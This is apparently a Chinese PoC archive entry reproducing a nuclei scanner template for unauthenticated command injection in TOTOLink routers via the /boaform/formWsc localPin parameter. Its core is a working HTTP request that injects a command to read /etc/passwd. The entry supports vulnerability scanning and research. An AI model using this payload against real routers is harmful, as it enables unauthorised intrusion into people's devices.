---
title: 'totolink-boaform-rce: TOTOLink Router - Remote Command Execution'
cve: ''
severity: 高危
type: ''
vendor: totolink
product: TOTOLink Router
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/totolink-boaform-rce.yaml
biupoc_url: https://poc.biu.life/ti/FosFjvx-c-VBhlcMv2_aFmPMowsyLYX-2-x15LRwsiG6aMGWoEd8KM27vggdfqQDmIVFLpm9piMaSt6a6MUdKi7RlggqeGlg3OFW8PW9LC7u7bfXgxr8
references:
- https://pentest-tools.com/vulnerabilities-exploits/totolink-router-remote-command-execution_27315
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/totolink-boaform-rce.yaml
- https://www.vulncheck.com/advisories/totolink-n300rt-boa-formwsc-rce
- https://github.com/fizz-is-on-the-way/Iot_vuls/blob/main/N150RT/RCE_formWsc/README.md
- https://s4e.io/tools/totolink-router-remote-code-execution
- https://www.exploit-db.com/exploits/37626
- https://www.exploit-db.com/exploits/37623
- https://unit42.paloaltonetworks.com/totolink-x6000r-vulnerabilities/
---

# totolink-boaform-rce: TOTOLink Router - Remote Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FosFjvx-c-VBhlcMv2_aFmPMowsyLYX-2-x15LRwsiG6aMGWoEd8KM27vggdfqQDmIVFLpm9piMaSt6a6MUdKi7RlggqeGlg3OFW8PW9LC7u7bfXgxr8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：TOTOLink Router
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

TOTOLink routers are vulnerable to unauthenticated remote command execution via the /boaform/formWsc endpoint. An attacker can inject OS commands through the localPin parameter.

## PoC

```yaml
id: totolink-boaform-rce

info:
  name: TOTOLink Router - Remote Command Execution
  author: ritikchaddha
  severity: critical
  description: |
    TOTOLink routers are vulnerable to unauthenticated remote command execution via the /boaform/formWsc endpoint. An attacker can inject OS commands through the localPin parameter.
  reference:
    - https://github.com/fizz-is-on-the-way/Iot_vuls/blob/main/N150RT/RCE_formWsc/README.md
  classification:
    cwe-id: CWE-78
  metadata:
    max-request: 2
    product: TOTOLINK
    fofa-query: title="TOTOLINK"
  tags: totolink,rce,router,boaform,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code==200'
          - 'contains(tolower(body), "totolink")'
        condition: and
        internal: true

  - raw:
      - |
        POST /boaform/formWsc HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        targetAPMac=001A2B3C4D5E&targetAPSsid=3232&submit-url=aaaaaa&localPin=aaaa%20||%20cat%20/etc/passwd

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022015273a94d319b86a2a5a2c236da7f179670910ac0359250a2e1f9a558ab7301602210083338915aab313861f06ccfa6b1a98627100bbd08e6ef64d3d362fcd90dcdeb5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_totolink-boaform-rce-totolink-router-remote-command-execution.yaml`](../../pocs/2025/2025_totolink-boaform-rce-totolink-router-remote-command-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/totolink-boaform-rce.yaml
- https://pentest-tools.com/vulnerabilities-exploits/totolink-router-remote-command-execution_27315
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/totolink-boaform-rce.yaml
- https://www.vulncheck.com/advisories/totolink-n300rt-boa-formwsc-rce
- https://github.com/fizz-is-on-the-way/Iot_vuls/blob/main/N150RT/RCE_formWsc/README.md
- https://s4e.io/tools/totolink-router-remote-code-execution
- https://www.exploit-db.com/exploits/37626
- https://www.exploit-db.com/exploits/37623
- https://unit42.paloaltonetworks.com/totolink-x6000r-vulnerabilities/
